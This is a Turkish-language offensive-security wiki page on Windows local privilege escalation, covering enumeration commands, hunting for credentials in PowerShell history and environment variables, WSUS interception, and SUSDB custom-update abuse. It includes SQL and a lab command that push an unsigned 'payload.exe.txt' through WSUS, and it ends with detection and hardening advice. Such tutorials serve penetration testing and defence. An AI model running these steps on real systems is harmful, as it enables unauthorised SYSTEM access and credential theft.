# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Windows Yerel Ayrıcalık Yükseltme

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Windows'ta yerel ayrıcalık yükseltme vektörlerini aramak için en iyi araç:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Bu sayfa, çeşitli temel kılavuzlardaki genel Windows ayrıcalık yükseltme yöntemlerini bir araya getiriyor.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Uygulamalı numaralandırma akışı, topluluk atölyelerinden ve kontrol listelerinden de yararlanıyor.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Tarihî saldırı materyalleri arasında Windows ayrıcalık yükseltme konulu DerbyCon sunumu da yer alıyor.<sup>[[5]](#references)</sup>

Kısa bir gözden geçirme için [yerel ayrıcalık yükseltme kontrol listesini](../checklist-windows-privilege-escalation.md) kullanın.

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Windows'a Giriş Kuramı

### <span class="translation-source-anchor" id="access-tokens"></span>Erişim Belirteçleri

**Windows erişim belirteçlerinin ne olduğunu bilmiyorsanız devam etmeden önce şu sayfayı okuyun:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL'ler - DACL'ler/SACL'ler/ACE'ler

**ACL'ler - DACL'ler/SACL'ler/ACE'ler hakkında daha fazla bilgi için şu sayfaya göz atın:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Bütünlük Düzeyleri

**Windows'taki bütünlük düzeylerinin ne olduğunu bilmiyorsanız devam etmeden önce şu sayfayı okuyun:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Windows Güvenlik Denetimleri

Windows'ta **sistemi numaralandırmanızı**, yürütülebilir dosyaları çalıştırmanızı engelleyebilecek, hatta **faaliyetlerinizi tespit edebilecek** çeşitli unsurlar vardır. Ayrıcalık yükseltme numaralandırmasına başlamadan önce aşağıdaki **sayfayı** **okumalı** ve tüm bu **savunma** **mekanizmalarını** **numaralandırmalısınız** :


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Fiziksel erişim, çevrimdışı bir UEFI NVRAM düzenlemesini önyükleme öncesi DMA'ya ve Windows `SYSTEM` belleğine yama uygulama zincirine de dönüştürebilir:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Yönetici Koruması / UIAccess sessiz yükseltme

`RAiLaunchAdminProcess` aracılığıyla başlatılan UIAccess süreçleri, AppInfo güvenli yol denetimleri atlandığında istem göstermeden Yüksek IL düzeyine ulaşmak için kötüye kullanılabilir. UIAccess/Yönetici Koruması atlatma iş akışına özel sayfaya buradan göz atın:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Güvenli Masaüstü erişilebilirlik kayıt defteri yayılımı, SYSTEM düzeyinde keyfî kayıt defteri yazma işlemi (RegPwn) için kötüye kullanılabilir:<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Yeni Windows derlemelerinde, ayrıcalıklı yerel NTLM kimlik doğrulamasının yeniden kullanılan bir SMB TCP bağlantısı üzerinden yansıtıldığı **keyfî bağlantı noktalı SMB** LPE yolu da ortaya çıktı:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Sistem Bilgileri

Mevcut bir PowerShell oturumundan yerel envanter çıkarmak için [.NET ile Windows Numaralandırma](../basic-powershell-for-pentesters/dotnet-enumeration.md) sayfasına bakın. Bu örnekler, ayrı numaralandırma yürütülebilir dosyaları başlatmadan aşağıdaki denetimleri tamamlar.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Sürüm bilgilerini numaralandırma

Windows sürümünde bilinen bir güvenlik açığı olup olmadığını kontrol edin (uygulanan yamaları da kontrol edin).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Sürüm Açıkları

Microsoft güvenlik açıkları hakkında ayrıntılı bilgi aramak için bu [site](https://msrc.microsoft.com/update-guide/vulnerability) kullanışlıdır. Bu veritabanında 4.700'den fazla güvenlik açığı bulunur ve Windows ortamlarının **muazzam bir saldırı yüzeyi** sunduğunu gösterir.

**Sistemde**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas, watson'ı içerir)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — işletim sistemi derlemesini, yüklü güncelleştirmeleri ve seçili olası güvenlik bültenlerini listeler; bir sonucu geçerli kabul etmeden önce tam ürün ve yerine geçen güncelleştirmeleri doğrulayın.

Sürüme özgü yerel bir açıktan yararlanmak için, işletim sistemi mimarisinin yanı sıra **çalışan işlemin mimarisini** de kontrol edin. 64 bit Windows'ta, 32 bit bir işlem [WOW64 dosya sistemi yönlendirmesine](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector) tabidir: `%windir%\System32` genellikle 32 bit sistem dizinine karşılık gelir, `%windir%\Sysnative` ise bu işlemin yerel sistem dizinine erişmesini sağlar. Bu takma ad 64 bit işlemlerde kullanılamaz. Bir işletim sistemi derlemesi veya eksik KB adayı, açıktan yararlanılabileceğini kanıtlamaz; çalışan derlemeyi, yüklü ya da onun yerini alan güncelleştirmeyi, işlem mimarisini, ve açıkla ilgili önkoşulları, söz konusu sorun için yayımlanan [Microsoft güvenlik bülteniyle](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) karşılaştırın.

Hizmet belleği bozulması örneği için [istemcinin denetlediği MIDI paylaşımlı bellek halkası uzaklıklarına](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions) bakın. Yayımlanan yığın uzaklıkları yalnızca test edilen derleme için geçerlidir; `LOCAL SERVICE` düzeyine ulaşmak, `SYSTEM` düzeyine geçişteki sonraki [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) adımından farklıdır.<sup>[[44]](#references)</sup>

**Sistem bilgileriyle yerel olarak**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Açıklara ilişkin GitHub depoları:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Ortam

Ortam değişkenlerinde kayıtlı herhangi bir kimlik bilgisi/Juicy bilgisi var mı?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>PowerShell Geçmişi

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Yazılabilir bir [PowerShell profili](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) ayrı bir başlangıçta çalıştırma ipucudur; bunu ayrıcalık yükseltme olarak değerlendirmeden önce daha ayrıcalıklı bir kullanıcının bu profili gerçekten yükleyip yüklemediğini kontrol edin.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>PowerShell Transkript Dosyaları

Bunu nasıl etkinleştireceğinizi [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/) bölümünde öğrenebilirsiniz

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` yalnızca bir örnektir. [PowerShell transkripsiyon ilkesi](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) normalde her kullanıcının Belgeler klasörüne yazar, ancak bir `OutputDirectory` ayarı veya `Start-Transcript -OutputDirectory`, dosyaları paylaşılan ya da gizli bir klasöre yönlendirebilir. Bir transkripti incelemeden önce etkin çıktı yolunu ve dosya ACL'sini kontrol edin: transkript, kimlik bilgileri dâhil komut bağımsız değişkenleri ve çıktılar içerebilir. Okunabilir bir döküm, yalnızca içeriği kullanılabilir ve daha yüksek ayrıcalıklara sahip bir kimliği ortaya çıkarıyorsa ve bu kimlikle ilgili bağlamda oturum açılabiliyorsa bir ipucu niteliğindedir.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>PowerShell Modül Günlüğü

PowerShell işlem hattı yürütmelerinin ayrıntıları; yürütülen komutları, komut çağrılarını ve betiklerin bazı bölümlerini kapsayacak şekilde kaydedilir. Ancak yürütmenin tüm ayrıntıları ve çıktı sonuçları kaydedilmeyebilir.

Bunu etkinleştirmek için belgelerdeki "Transcript files" (Döküm dosyaları) bölümündeki talimatları izleyin ve **"Powershell Transcription"** yerine **"Module Logging"** seçeneğini belirleyin.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

PowerShell günlüklerindeki son 15 olayı görüntülemek için şu komutu çalıştırabilirsiniz:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **Betik Bloğu Günlüğü**

Betik yürütmesinin tüm etkinlikleri ve içeriği eksiksiz biçimde kaydedilir; böylece her kod bloğu çalıştırılırken belgelenir. Bu süreç, adli incelemeler ve kötü amaçlı davranışların analizi için değerli olan, her etkinliğin kapsamlı bir denetim izini korur. Yürütme sırasında tüm etkinlikler belgelenerek sürece ilişkin ayrıntılı bilgiler sağlanır.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Betik Bloğu günlük olayları, Windows Olay Görüntüleyicisi'nde şu yolda bulunabilir: **Uygulama ve Hizmet Günlükleri > Microsoft > Windows > PowerShell > Operational**.\
Son 20 olayı görüntülemek için şunu kullanabilirsiniz:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>İnternet Ayarları

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Sürücüler

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Önceki kılavuz, riski şöyle özetlemişti:

Güncellemeler http**S** yerine http kullanılarak istenirse sistemi tehlikeye atabilirsiniz.

HTTP WSUS uç noktası, güncelleme meta verilerinin araya girilerek değiştirilmesi olasılığını incelemek için bir ipucudur. İstismar ayrıca istemcinin bu WSUS sunucusunu kullanıp kullanmadığına, saldırganın trafiği engelleyip engelleyemediğine veya kontrol edip edemediğine ve istemcinin güncellemelere ilişkin güven ve yükleme ilkelerine bağlıdır. URL tek başına kod yürütüldüğünü kanıtlamaz. [Microsoft, WSUS meta verileri için TLS kullanılmasını önerir](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Ağda SSL kullanmayan bir WSUS güncellemesi olup olmadığını kontrol etmek için cmd'de şu komutu çalıştırarak başlayın:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Ya da PowerShell'de şu komutu çalıştırın:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Şunlardan biri gibi bir yanıt alırsanız:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

Ve `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` veya `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` değeri `1` ise.

İlk uygulanabilirlik ifadesi şöyleydi:

Bu durumda, **istismar edilebilir.** Son kayıt defteri değeri 0 ise WSUS girdisi yok sayılır.

`UseWUServer` `1` olduğunda, Windows Update yapılandırılmış intranet hizmetini kullanır. Bu, HTTP araya girme yolu için bir ön koşulu doğrular; ancak araya girmenin, kötü amaçlı güncellemelerin kabul edilmesinin veya yükseltilmiş ayrıcalıklarla yükleme yapılmasının mümkün olduğunu kanıtlamaz. `0` olduğunda, bu ilke söz konusu yapılandırılmış WSUS uç noktasını seçmez.

Bu güvenlik açıklarından yararlanmak için şu araçları kullanabilirsiniz: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)— Bunlar, SSL kullanmayan WSUS trafiğine “sahte” güncellemeler enjekte etmek için silahlandırılmış MiTM istismar betikleridir.

Araştırmayı buradan okuyun:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Raporun tamamını buradan okuyun**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Temel olarak bu, bu hatanın yararlandığı açıktır:

> Yerel kullanıcı vekilimizi değiştirme gücümüz varsa ve Windows Güncellemeleri Internet Explorer ayarlarında yapılandırılan vekili kullanıyorsa, kendi trafiğimizi araya girerek yakalamak ve varlığımızda yükseltilmiş ayrıcalıklara sahip bir kullanıcı olarak kod çalıştırmak için [PyWSUS](https://github.com/GoSecure/pywsus)'u yerel olarak çalıştırabiliriz.
>
> Ayrıca, WSUS hizmeti geçerli kullanıcının ayarlarını kullandığından, kullanıcının sertifika deposunu da kullanır. WSUS ana bilgisayar adı için kendinden imzalı bir sertifika oluşturup bu sertifikayı geçerli kullanıcının sertifika deposuna eklersek, hem HTTP hem de HTTPS WSUS trafiğini araya girerek yakalayabiliriz. WSUS, sertifikada ilk kullanıma güven türünde bir doğrulama uygulamak için HSTS benzeri mekanizmalar kullanmaz. Sunulan sertifika kullanıcı tarafından güvenilir kabul ediliyorsa ve doğru ana bilgisayar adına sahipse, hizmet tarafından kabul edilir.

Bu güvenlik açığından [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) aracıyla yararlanabilirsiniz (araç kullanıma sunulduğunda).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>WSUS yöneticisinin denetimindeki güncellemeler

Geçerli kimliğin bir WSUS sunucusunda güncellemeleri **yayımlayıp onaylayabildiği** ayrı bir yol da vardır. Sunucunun `WSUS Administrators` grubundaki etkin üyeliği ve devredilmiş WSUS izinlerini denetleyin, ardından onaylanmış bir güncellemeyi alacak istemci bilgisayar grubunu belirleyin. [Microsoft, güncellemeleri onaylamak için WSUS Administrator ayrıcalıkları gerektirir](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), ve [yayımlama güven ilişkisini açıklar](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): istemciler, yerel olarak yayımlanan içerik için kullanılan imzalama sertifikasına güvenmelidir. Bunu bir ayrıcalık yükseltme yolu olarak değerlendirmeden önce aday güncellemenin imzalandığını ve kabul edildiğini, hedef için geçerli olduğunu ve daha ayrıcalıklı bir bağlamda yüklendiğini doğrulayın. Tek başına bir HTTP `WUServer` değeri veya grup adı bu koşulların sağlandığını göstermez.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>SUSDB özel güncelleme istismarı: `.txt`/`.esd` üzerinden imzasız yükler

Bu, HTTP WSUS bağlantısının araya girerek yakalanmasından farklı bir güven sınırı ihlalidir: ön koşul, özel bir güncelleme yayımlamak ve onaylamak için **`SUSDB` WSUS veritabanındaki saklı yordamları** kullanmaya yetecek erişime sahip olmaktır. Uygulanabilir giriş yollarından biri, yukarı akıştaki bir WSUS bilgisayar hesabını `SUSDB`'yi barındıran ayrı bir MSSQL sunucusuna aktarmaktır; tam ön koşul dağıtıma bağlıdır, bu nedenle SQL yöneticisi haklarınız olduğunu varsaymak yerine önce `EXECUTE` izinlerini listeleyin.<sup>[[38]](#references)[[39]](#references)</sup>

WSUS istemci kimlik doğrulamasını HTTP/8530 üzerinden LDAP, SMB veya AD CS'ye aktaran ayrı saldırı yolu için [NTLM aktarımı için WSUS HTTP'den yararlanma](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8) bölümüne bakın.

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Harici veritabanı aktarımını ve yordam izinlerini doğrulayın

WSUS'un harici bir SQL Server kullandığı dağıtımlarda öncelikle WSUS sunucusu hesabının veritabanında kimlik doğrulaması yapıp yapamadığını ve NTLM aktarımının bu dinleyiciye ulaşıp ulaşmadığını kontrol edin. Sunucunun SQL rolü, doğrudan tablo yazma işlemleri engellense bile güncelleme yayımlama yordamlarını kullanıma açabilir; `UPDATE` işleminin `SUSDB` üzerinde başarısız olması, yayımlamanın engellendiğini kanıtlamaz. Özel bir güncelleme denemeden önce yetkili bir SQL oturumunda etkin kimliği, rol üyeliğini ve yordam izinlerini inceleyin.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Geçerli güncelleme meta verilerini yeniden oluştururken canlı yordam tanımları ve kurulu `SoftwareDistributionPackage.xsd` dosyası işe yarar. Bir paket üst öğesi ve yük verisi alt öğesinin her biri `UpdateIdentity` (parça türü `1`), `LocalizedProperties` (`4`) ve `ExtendedProperties` (`2`) gerektirir; her `spImportUpdate` çağrısının döndürdüğü yerel revizyon kimliğini kaydedin ve paket ilişkisini, özet değerlerini, boyutu, içerik URL'sini ve revizyonu tutarlı tutun. Bu, durum bilgisi tutan bir yayımlama iş akışıdır; dolayısıyla depolanmış bir yordam çağrısının başarılı olması, istemci tarafında yürütmenin kanıtı değildir.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Güncellemeyi oluşturun, hedefleyin ve onaylayın

Özel güncelleme iş akışı, kısıtlı bir yayımlama API'si olarak meşru WSUS yordamlarını kullanır. Önemli durum geçişleri şunlardır:<sup>[[38]](#references)</sup>

| Aşama | İlgili depolanmış yordamlar |
| --- | --- |
| Güncelleme meta verilerini içe aktar | `spImportUpdate` |
| Ön koşul, yerelleştirilmiş ve genişletilmiş XML parçalarını depola | `spSaveXMLFragment` |
| İçerik özetini saldırganın denetimindeki URL ile ilişkilendir | `spSetBatchURL` |
| Bir bilgisayar grubunu listele/oluştur ve istemciyi ekle | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Bu grup için kurulumu onayla | `spDeployUpdate`; `@actionID = 0` ve `@isAssigned = 1` ile |

Dosya adı, özetler, boyut ve `CommandLineInstallation` işleyicisi, içe aktarılan meta veriler/parçalar arasında birbiriyle uyumlu olmalıdır. İçerik URL'sini ve hedef grubu atadıktan sonra son onay aşağıdakine benzer; örnek GUID'leri yeniden kullanmak yerine yeni güncelleme, grup ve dağıtım tanımlayıcıları kullanın.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Uzantı kaynaklı imza atlatma

WSUS normalde imzasız, rastgele yürütülebilir içeriği reddeder. Ancak `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` .NET `VerifyFile` yolu, sağlanan dosya adı `.txt` veya `.esd` ile bittiğinde sertifika denetimi bayrağını false olarak ayarlar; `CheckCertificateSignature`, baytların metin veya geçerli bir ESD görüntüsü olduğu önceden kanıtlanmadan atlanır. Bu nedenle, örneğin `payload.exe.txt` adlı değiştirilmemiş bir PE, içerik doğrulamasından geçebilir ve daha sonra güncellemenin komut satırı kurulum işleyicisi tarafından başlatılabilir. Bu, imza sahteciliği değil, bir ilke/tür karışıklığı hatasıdır.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>BITS uyumlu hazırlama ve otomasyon

`spDeployUpdate` çağrısı WSUS'un kaydedilen içeriği getirmesini sağlar. Kaynağın BITS'in HTTP beklentilerini karşılaması gerekir: erişilebilir bir URL tek başına yeterli değildir; çünkü aktarımda başlangıçta `HEAD`/`GET` akışı ve bayt aralığı istekleri kullanılır. Range desteği olmayan bir sunucu, BITS'in Range protokol başlığını gerektirdiğini belirten WSUS eşitleme `EventId=364` olayını üretir.<sup>[[39]](#references)</sup>

Araştırma amaçlı PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious), içe aktarma/parça/URL/grup/dağıtım zinciri için gereken SQL'i oluşturur, bu SQL'i çalıştırmaya yönelik değiştirilmiş bir MSSQL istemcisi içerir ve içerik hazırlama için `BitsWebServer.py` dosyasını sunar. Yetkili bir laboratuvarda kullanılabilecek asgari komut şöyledir:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Etkileşimsiz yürütme ve yeniden deneme yoluyla kalıcılık

İstemci tarafındaki etkileşim ilkeye bağlıdır. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, `4 - Auto download and schedule install` seçeneği, onaylanmış bir güncellemenin, kullanıcı tarafından elle seçilmesine gerek kalmadan yapılandırılmış zamanlamaya göre indirilip yüklenmesini sağlar. Testlerde, güncellemesi başarısız/tamamlanmamış durumda kalan bir yük, geri çağırma işlemi sona erdikten hemen sonra yeniden sunuldu; dolayısıyla yeniden deneme davranışı yinelenen yürütme yoluyla kalıcılığa dönüşebilir; istemci güncellemenin başarısız olduğunu gösterdiği için bu durum dikkat çeker.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Tespit ve güçlendirme odakları

Bu zincirde sunucu ve istemci tarafında incelenebilecek yararlı noktalar şunlardır:<sup>[[39]](#references)</sup>

- `SUSDB` üzerinde `spCreateTargetGroup`, `spSetBatchURL` ve `spDeployUpdate` yürütmelerini denetleyin; yeni hedefleme gruplarını, harici içerik kaynaklarını, `.txt`/`.esd` güncelleme yüklerini ve beklenmeyen hesaplar (özellikle bilgisayar hesabı olmayanlar) tarafından yapılan dağıtımları inceleyin.
- `C:\Program Files\Update Services\LogFiles` konumunda `ContentSyncAgent`, `FileVerified`, yanlış yazılmış `FileVerficationFailed` ve `EventId=364` kayıtlarını inceleyin; doğrulamayı uzantı ve içeriğin sihirli baytlarıyla ilişkilendirin, yalnızca son eke güvenmeyin.
- Tekrarlayan Windows Update başarısızlıklarını/yeniden denemelerini ve `.txt` ya da `.esd` adlı içeriklerden kaynaklanan PE yürütmelerini veya beklenmeyen alt süreç/ağ etkinliklerini arayın.
- Desteklendiği yerlerde veritabanı hizmetinde Kimlik Doğrulaması için Genişletilmiş Korumayı zorunlu kılın ve veritabanına ağ erişimini WSUS sunucusu ile yetkili yönetim sistemleriyle sınırlandırın. Özel güncelleme yordamları üzerindeki `EXECUTE` haklarını en aza indirin ve denetleyin.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Üçüncü Taraf Otomatik Güncelleyicileri ve Aracı IPC'si (yerel ayrıcalık yükseltme)

Birçok kurumsal aracı, localhost üzerinde bir IPC arayüzü ve ayrıcalıklı bir güncelleme kanalı sunar. Kayıt işlemi bir saldırganın sunucusuna yönlendirilebiliyorsa ve güncelleyici sahte bir kök CA'ya ya da zayıf imzalayan denetimlerine güveniyorsa, yerel bir kullanıcı SYSTEM hizmetinin yükleyeceği kötü amaçlı bir MSI gönderebilir. Genelleştirilmiş bir tekniği (Netskope stAgentSvc zincirini temel alan – CVE-2025-0309) burada görün:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (TCP 9401 üzerinden SYSTEM)

Sürüme özgü özgün açıklama ve keşif notu şöyleydi:

Veeam B&R < `11.0.1.1261`, saldırganın denetimindeki iletileri işleyen ve **TCP/9401** üzerinden localhost'ta bir hizmet sunar; bu, **NT AUTHORITY\SYSTEM** olarak rastgele komutlar çalıştırılmasına olanak tanır.<sup>[[12]](#references)</sup>

- **Keşif**: örneğin `netstat -ano | findstr 9401` ve `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` ile dinleyiciyi ve sürümü doğrulayın.

Veeam Backup & Replication ve Cloud Connect, varsayılan olarak **TCP/9401 üzerinde** çalışan temel bir yedekleme hizmeti kullanır. [Veeam'in duyurusu](https://www.veeam.com/kb4424), yedekleme ağı sınırları içinde şifrelenmiş yapılandırma veritabanı kimlik bilgilerinin kimlik doğrulaması olmadan ifşa edilmesini açıklar; ayrı bir herkese açık PoC, **NT AUTHORITY\SYSTEM** olarak komut çalıştırma yolunu gösterir.<sup>[[12]](#references)</sup> Hizmet localhost dışındaki adreslere de bağlanabilir; bu nedenle gerçek adresini ve PID'sini kontrol edin.

- **Keşif**: TCP/9401'in `Veeam.Backup.Service.exe` işlemine ait olduğunu doğrulayın, ardından yüklü ürünü ve yama meta verilerini inceleyin. `netstat -ano | findstr 9401` ve `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` ipucu verir ancak yama durumunu tam olarak doğrulamaz.
